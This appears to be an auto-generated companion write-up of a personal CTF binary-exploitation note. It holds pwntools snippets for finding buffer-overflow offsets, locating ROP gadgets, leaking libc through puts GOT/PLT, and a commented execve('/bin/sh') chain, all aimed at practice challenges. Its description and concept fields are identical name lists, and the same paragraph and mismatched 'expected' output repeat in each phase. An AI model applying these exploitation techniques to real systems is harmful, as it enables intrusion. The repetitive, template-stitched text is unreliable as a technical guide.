# pwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A49D7F391C447817`
> Repository: jesusgavancho/obsidian
> Original path: notes/pwn.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/notes/pwn.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Leaking libc: loopy - NaCTF 2021 dROPit - NaCTF 2020 Full Protection - ASIS CTF Quals 2020 got-2-learn-libc - Pico CTF 2018 Format string attacks (Writing to an arbritrary address): global warming - CSI (VIT) CTF 2020 format1 - NaCTF 2019 format - NaCTF 2020 GOT overwrite: echo-back - Pico CTF 2018

## Concept

Leaking libc: loopy - NaCTF 2021 dROPit - NaCTF 2020 Full Protection - ASIS CTF Quals 2020 got-2-learn-libc - Pico CTF 2018 Format string attacks (Writing to an arbritrary address): global warming - CSI (VIT) CTF 2020 format1 - NaCTF 2019 format - NaCTF 2020 GOT overwrite: echo-back - Pico CTF 2018

## Objective

Reproduce the documented solution for pwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- pwntools
- pwntools (command 2)
- pwntools (command 3)

## Tools

python, pwntools, gdb, checksec, objdump, strings, file, ghidra, radare2, ltrace, strace

## Phases

### analysis: pwntools

Searching for strings: payload += p64(next(libc.search(b'/bin/sh'))) flat(*args, preprocessor = None, length = None, filler = de_bruijn(), word_size = None, endianness = None, sign = None) -> str. Strings are inserted directly while numbers are packed using the pack() function: flat({32:'1337'}) To only see error logs: context.log_level = 'error' Need to use io.interactive or io.wait (?) Use recv() to receive everything up till that point. While writing your exploit script keep io.interactive()

```python
x = 4 #x=8 for 64-bit
io.sendline(cyclic(200, n=x))
io.wait()
core = io.corefile
offset = cyclic_find(core.read(core.esp, x), n=x) #rsp for 64 bit
offset -= x # wherever the sequence is found, we replace it
```

**Expected:** $pwn cyclic 200
pwn cyclic -l 0xdeadbeef

### analysis: pwntools (command 2)

Searching for strings: payload += p64(next(libc.search(b'/bin/sh'))) flat(*args, preprocessor = None, length = None, filler = de_bruijn(), word_size = None, endianness = None, sign = None) -> str. Strings are inserted directly while numbers are packed using the pack() function: flat({32:'1337'}) To only see error logs: context.log_level = 'error' Need to use io.interactive or io.wait (?) Use recv() to receive everything up till that point. While writing your exploit script keep io.interactive()

```python
# finding gadgets
pop_rdi = (rop.find_gadget(['pop rdi', 'ret']))[0]
```

**Expected:** $pwn cyclic 200
pwn cyclic -l 0xdeadbeef

### analysis: pwntools (command 3)

Searching for strings: payload += p64(next(libc.search(b'/bin/sh'))) flat(*args, preprocessor = None, length = None, filler = de_bruijn(), word_size = None, endianness = None, sign = None) -> str. Strings are inserted directly while numbers are packed using the pack() function: flat({32:'1337'}) To only see error logs: context.log_level = 'error' Need to use io.interactive or io.wait (?) Use recv() to receive everything up till that point. While writing your exploit script keep io.interactive()

```python
# leaking libc
elf = ELF('./vuln', checksec=False)
rop = ROP(elf)

#rop.raw(0)
#rop.raw(unpack(b'abcd'))
#rop.raw(2)

#rop.call('read',[4,5,6])
#rop.exit()

#rop.write(7,8,9)
#print(rop.dump())

#rop.call('execve', ['/bin/sh', [['/bin/sh'], ['-p'], ['-c'], ['ls']], 0])
#print(rop.chain())

pop_rdi = (rop.find_gadget(['pop rdi', 'ret']))[0]
puts_got = elf.got['puts']
puts_plt = elf.plt['puts']
main_plt = elf.symbols['main']

rop = offset + p64(pie+pop_rdi) + p64(pie+puts_got) + p64(pie+puts_plt) +
p64(pie+main_plt)
```

**Expected:** $pwn cyclic 200
pwn cyclic -l 0xdeadbeef

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `notes/pwn.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/notes/pwn.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
